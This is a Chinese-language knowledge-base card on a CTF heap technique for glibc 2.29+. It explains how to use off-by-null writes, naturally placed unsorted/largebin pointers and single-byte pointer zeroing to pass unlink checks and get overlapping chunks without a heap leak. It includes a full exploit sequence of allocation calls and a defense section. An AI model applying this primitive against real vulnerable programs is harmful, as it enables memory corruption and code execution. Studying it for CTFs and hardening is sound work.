---
id: binary-pwn-heap-offby-null-high-glibc-bin-ptr-fake-chunk-unlink-overlap
title: 高版本 glibc off-by-null：不泄露堆地址，借 unsorted/largebin 链表指针天然落位伪造 fake chunk 的 fd/bk，再用单字节清零（0x…20→0x…00）把双向指针挪到 fake chunk 上完成 unlink 与堆块重叠
type: scenario
domain: binary
path: binary/pwn/heap
technique: offby-null-high-glibc-bin-ptr-fake-chunk-unlink
tags:
- pwn
- heap
- glibc
- glibc229
- glibc238
- off-by-null
- unlink
- fake-chunk
- chunk-overlap
- unsorted-bin
- large-bin
- prev-size
- ctf
cve: []
severity: high
confidence: high
status: verified
affected_versions: glibc 2.29+（原文口径：2.29 起 consolidate backward 增加 chunksize(p)!=prev_size 检查，旧的 off-by-null 手法失效；原文调试环境称 glibc 2.38）
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1146
  verified_at: '2026-12-13T10:43:36+08:00'
  notes: 已对照原文全文与18张图片核对；unsorted/largebin 指针天然落位、两次单字节挪指针、0xa91 fake chunk 与最终 off-by-null 布局均与图文一致，PoC 为原文代码整理未复跑；原文 2.29 与 2.38 版本表述存在不一致，卡内已按 2.29+ 与 2.38 调试环境表述
url: /docs/binary/pwn/heap/binary-pwn-heap-offby-null-high-glibc-bin-ptr-fake-chunk-unlink-overlap/
draft: false
kb_aliases:
- off by null 高版本利用
- 不泄露堆地址 off by null
- prev_size 校验绕过
- fd->bk == bk->fd 无泄露伪造
- off by null 部分覆盖指针
- 单字节 0x20→0x00 指针挪动
- fake chunk unlink 绕过 chunksize 检查
---

## 一句话结论

自 glibc 2.29 起向前合并会校验 `chunksize(p) == prev_size`，unlink 又要求 `fd->bk == bk->fd == p` 且 `fd_nextsize` 校验，拿不到堆地址时伪造 fake chunk 很难；本文手法不泄露堆地址：利用 unsorted bin 的插入顺序与 large bin 的链表指针"天然"写进 fake chunk 的 fd/bk 槽位（分别指向两个可控 chunk），再对这两个 chunk 的 bk/fd 各做一次单字节 off-by-null 把低字节 0x20 清成 0x00，使其恰好等于 fake chunk 地址，凑齐双向 unlink 条件；最后用 off-by-null 清掉受害块的 PREV_INUSE 并布置 prev_size=0xa90，free 时向前合并进 fake chunk 触发 unlink，得到跨越多个 chunk 的重叠块。

## 原理

- **2.29 的检查与失效原因**：合并代码在向前合并时执行：
  ```c
  if (!prev_inuse(p)) {
    prevsize = prev_size(p);
    size += prevsize;
    p = chunk_at_offset(p, -((long)prevsize));
    if (__glibc_unlikely(chunksize(p) != prevsize))
      malloc_printerr("corrupted size vs. prev_size while consolidating");
    unlink_chunk(av, p);
  }
  ```
  与低版本不同，按 prev_size 找到的前块必须真实存在且大小相符，无法像以前那样切出 UAF/overflow 来伪造；unlink 还要同时满足 `chunksize(p) == prev_size(next_chunk(p))`、`fd->bk == p`、`bk->fd == p` 以及 `fd_nextsize`/`bk_nextsize` 的双向链检查。
- **难点**：无堆地址泄露时，fake chunk 的 fd/bk 无法直接写成真实 chunk 地址，`fd->bk == bk->fd == p` 无从对齐。
- **第一步：让 bin 指针"天然落位"**：把 fake chunk 的头部（prev_size/size 与 fd/bk 槽）布置在"大块已分配区的尾部 slack + 下一个空闲块头部之前的 0x20 空隙"里。按特定顺序释放（free(1)、free(4)、free(6)）后，unsorted bin 的链式插入会依次把邻居 chunk 地址写进这段区域，使 fake chunk 的 `fd`/`bk` 恰好等于两个可控 chunk 的地址；再用一次有意的合并（free(chunk3) 与 chunk4 前向合并成 0x860）与一次 `add(1, 0x438)` 从 unsorted 切割（触发 bin 排序，把两个 0x4xx 块收进 largebin、剩余 0x420 留在 unsorted），随后 `edit(1, 'a'*0x418 + p64(0xa91))` 在 slack 处写入 fake chunk 的 size=0xa91（覆盖 0x20 + 0x420 + 0x110 + 0x430 + 0x110，正好横跨后续 4 个 chunk 到 top）。
- **第二步：fd→bk 方向单字节挪指针**：另一个被释放 chunk（脚本中的 chunk3）的 bk 落在 `…c20`，而 fake chunk 地址是 `…c00`——两者只差最低字节。把 chunk3 重新申请回来，`edit(3, b'b'*8 + p8(0))` 用 off-by-null 把 bk 的最低字节清 0，bk 变为 `…c00 = fake chunk`，于是 fake→fd 指向该 chunk、该 chunk→bk 指回 fake，完成一组互指。
- **第三步：bk→fd 方向同样处理**：把另一个 chunk（脚本中的 chunk6）经 free/大块申请整理进 largebin，其 fd 同样指向 `…c20`；重新申请该块后 `edit(6, p8(0))` 再次单字节清零，fd 变为 `…c00 = fake chunk`，两个方向的 `fd->bk == bk->fd == p` 全部成立。
- **第四步：清 PREV_INUSE 触发向前合并**：受害块（`add(4, 0x9f8)` 得到的 0xa00 块，与 fake chunk 区域重叠）经 `edit(7, 'a'*0x100 + p64(0xa90) + p8(0))` 写入 prev_size=0xa90 并把自身 size 低字节清 0（0xa91→0xa00，PREV_INUSE 清零）。free 受害块时按 prev_size 找到 fake chunk：`chunksize(fake)=0xa90 == prev_size` 通过，unlink(fake) 的互指检查也因前两步成立，合并后得到 0xa90+ 的跨块重叠，可据此做后续的 UAF/覆盖。
- **为什么要加 0x18 对齐块**：off-by-null 只能把一个字节写成 0x00。若源指针与目标地址在高位字节就不同（如 `…be0` 对 `…c00`），单字节清零无法把它们对齐；在程序最前面多申请一个 0x18 的 chunk（占 0x20）整体平移堆布局，使相关地址只在最低字节不同（`…c20`→`…c00`），单字节清零才成立。
- **为什么成立（本质）**：fake chunk 的 fd/bk 不是"猜"出来的，而是 bin 链表维护过程自己写进去的真实 chunk 地址；off-by-null 只负责把这些真实地址的最低字节 0x20 改成 0x00，使其精确等于被伪造块的头地址，从而在不掌握堆基址的情况下满足 unlink 的双向链约束。

## 触发条件

- glibc 2.29+（存在 `chunksize(p) != prev_size` 检查与 unlink 互指检查）；原文调试环境 glibc 2.38。
- 存在 off-by-null 写（单字节 0x00 越界）；本例是 `edit` 长度恰好覆盖到下一块 size/prev_size 的最低字节。
- 能够控制释放顺序与申请大小，在堆上排出"大块已分配 + 空闲块"的布局，使 unsorted/largebin 链表指针落到 fake chunk 的 fd/bk 槽。
- 不需要堆地址泄露；需要能对指定索引重复 alloc/free/edit（用同一块反复构造两侧互指）。

## 利用步骤

1. 先在程序最前面申请一个 0x18 的小块做地址对齐（使后续指针只需清最低字节即可从 `…20` 变 `…00`），再布置 0x418/0x108/0x418/0x438/0x108/0x428/0x108 的块序列。
2. 依次 `free(1); free(4); free(6)`，让 unsorted bin 的链式插入把邻居地址写进 fake chunk 的 fd/bk 槽；`free(3)` 使其与 chunk4 前向合并成 0x860 大块。
3. `add(1, 0x438)` 从 unsorted 切割大块并触发 bin 排序（两个 0x4xx 块进 largebin），`edit(1, 'a'*0x418 + p64(0xa91))` 在 slack 处写入 fake chunk 的 size=0xa91。
4. `add(3, 0x418); add(4, 0x428); add(6, 0x418); free(6); free(3); add(3, 0x418); edit(3, b'b'*8 + p8(0))`：单字节把 chunk3 的 bk 从 `…c20` 清成 `…c00`（fd→bk 互指）。
5. `add(6, 0x418); free(4); free(6); add(4, 0x9f8); add(6, 0x428); edit(6, p8(0))`：同样单字节把 chunk6 的 fd 清成 fake chunk（bk→fd 互指）。
6. `add(8, 0x418); add(9, 0x38); edit(7, 'a'*0x100 + p64(0xa90) + p8(0))`：给受害块写 prev_size=0xa90 并清 PREV_INUSE。
7. `free(4)`：向前合并进 fake chunk，unlink 通过，得到跨多块的重叠 chunk，后续按题目目标继续利用。

## PoC

```python
# 原文完整利用序列（仅列堆操作；add/free/edit 为题目菜单封装）
add(0, 0x18)            # 地址对齐块：让后续指针只需清最低字节
add(1, 0x418)
add(2, 0x108)
add(3, 0x418)
add(4, 0x438)
add(5, 0x108)
add(6, 0x428)
add(7, 0x108)
# 构造 unsorted 链，让链表指针天然写入 fake chunk 的 fd/bk
free(1)
free(4)
free(6)
free(3)                 # 与 4 前向合并出 0x860
add(1, 0x438)           # 从 unsorted 切割，触发 bin 排序
edit(1, b"a" * 0x418 + p64(0xA91))   # 写入 fake chunk size（横跨 0x20+0x420+0x110+0x430+0x110）
add(3, 0x418)
add(4, 0x428)
add(6, 0x418)
free(6)
free(3)
add(3, 0x418)
edit(3, b"b" * 8 + p8(0))           # fd-->bk：chunk3.bk 低字节 0x20→0x00 指向 fake chunk
add(6, 0x418)
free(4)
free(6)
add(4, 0x9f8)           # 受害大块（0xa00，与 fake chunk 区域重叠）
add(6, 0x428)
edit(6, p8(0))                      # bk-->fd：chunk6.fd 低字节清零指向 fake chunk
add(8, 0x418)
add(9, 0x38)
edit(7, b"a" * 0x100 + p64(0xa90) + p8(0))  # 受害块 prev_size=0xa90 且清 PREV_INUSE
free(4)                 # 向前合并 + unlink，完成堆块重叠
```

原文以 pwndbg 逐步验证了 unsorted 链 6→4→1、合并出的 0x860、fake chunk 的 fd/bk 指向两个可控块、两次单字节清零后的互指，以及最终 free 后的重叠状态。PoC 为原文代码整理，未复跑。

## 变体与关联

- **与低版本 off-by-null 卡的区别**：`binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap` 利用的是 2.28 及之前缺少 `chunksize(p) != prev_size` 检查；本卡针对 2.29+ 检查存在时的绕过，核心是"bin 指针天然落位 + 单字节挪指针"。
- **与 House of Einherjar 卡的区别**：`binary-pwn-heap-house-of-einherjar-offby-null-fake-chunk-tcache-poison` 需要已知堆地址来布置 fake chunk 的自指 fd/bk；本卡明确不需要堆地址泄露，fd/bk 借助分配器自身写入。
- **与 2.38 应用卡的区别**：`binary-pwn-heap-glibc238-offby-null-largebin-tcache-perthread-stdout-stack-rop` 是已有泄露的题目利用链；本卡聚焦无泄露条件下 unlink 前置构造本身。
- **变体**：fd/bk 天然落位可换用其他 bin（unsorted 放置一侧、largebin 放置另一侧）；对齐块大小按目标地址差调整（关键是让源指针与目标地址仅最低字节不同）；若环境还有 safe-linking，需按对应指针加密方式核算。
- **边界**：off-by-null 只能写 0x00；跨版本字段与地址对齐需重排；若无 off-by-null 原语，此构造不成立。

## 检测与防御

- **加固**：glibc 已有 `chunksize(p) != prev_size` 与 unlink 互指检查，保持升级；可进一步校验 prev_size 指向块的 in-use 位与 fd/bk 是否落在合法堆区间。
- **检测**：出现 `…20`→`…00` 的单字节指针变化、fake chunk 的 fd/bk 指向活跃 chunk、`prev_size` 与其指示块的 size 精确相等且该块头位于已分配区块尾部 slack、free 后出现跨越多个原 chunk 的大块（如 0xa90+）等异常。
- **缓解**：堆元数据完整性校验（如 Safe-linking 扩展到 bin 指针、chunk 头校验和）、编译期加固与输入长度严格校验以消除 off-by-null 写点。
